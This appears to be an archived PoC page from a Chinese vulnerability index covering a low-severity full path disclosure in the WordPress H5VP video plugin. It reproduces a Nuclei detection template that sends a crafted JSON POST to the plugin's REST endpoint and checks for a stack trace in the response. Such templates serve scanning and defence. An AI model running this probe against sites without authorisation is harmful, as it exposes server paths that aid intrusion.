---
title: 'wp-h5vp-fpd: WordPress H5VP Plugin - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress H5VP Plugin
published: '2026-02-03'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-h5vp-fpd.yaml
biupoc_url: https://poc.biu.life/ti/BavchYOxKsCOQRRqHZ2mZE_dFs0POzY8APvoE6Gv6p1eJc6t_Ih4WhDNdWfEyJzlHGHy8tkELrKk8gCF1nSdUQw4-qusX_EQcmSVy__0jo5k
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-h5vp-plugin-full-path-disclosure_28756
- https://s4e.io/tools/wordpress-h5vp-plugin-full-path-disclosure-detection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/f9964b2880c365661a13719ab99fa47b2e570986
- https://github.com/projectdiscovery/nuclei-templates
---

# wp-h5vp-fpd: WordPress H5VP Plugin - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BavchYOxKsCOQRRqHZ2mZE_dFs0POzY8APvoE6Gv6p1eJc6t_Ih4WhDNdWfEyJzlHGHy8tkELrKk8gCF1nSdUQw4-qusX_EQcmSVy__0jo5k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress H5VP Plugin
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

The WordPress H5VP video plugin diclosed full server paths in stack traces when processing video requests.

## PoC

```yaml
id: wp-h5vp-fpd

info:
  name: WordPress H5VP Plugin - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    The WordPress H5VP video plugin diclosed full server paths in stack traces when processing video requests.
  reference:
    - https://wordpress.org/plugins/html5-video-player/
  tags: misconfig,wordpress,plugin,h5vp,disclosure,fpd

variables:
  name: '{{randstr}}'

http:
  - raw:
      - |
        POST /wp-json/h5vp/v1/video HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"title":"{{name}}","type":"youtube","src":"{{name}}","user_id":"1"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 500'
          - 'contains_all(body, "Uncaught Error", "html5-video-player", "VideoController.php")'
          - 'contains(content_type, "application/json")'
        condition: and
# digest: 4a0a00473045022100b76a5f361bd62f6cec13bc127f2f62f51af6406a12d194b00bace02eac9c768f02206280890dd4c7e4d1d202ec9cef75ea67d65cd4bb019717b1da34fc37af5a8bb0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-h5vp-fpd-wordpress-h5vp-plugin-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-h5vp-fpd-wordpress-h5vp-plugin-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-h5vp-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-h5vp-plugin-full-path-disclosure_28756
- https://s4e.io/tools/wordpress-h5vp-plugin-full-path-disclosure-detection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/f9964b2880c365661a13719ab99fa47b2e570986
- https://github.com/projectdiscovery/nuclei-templates
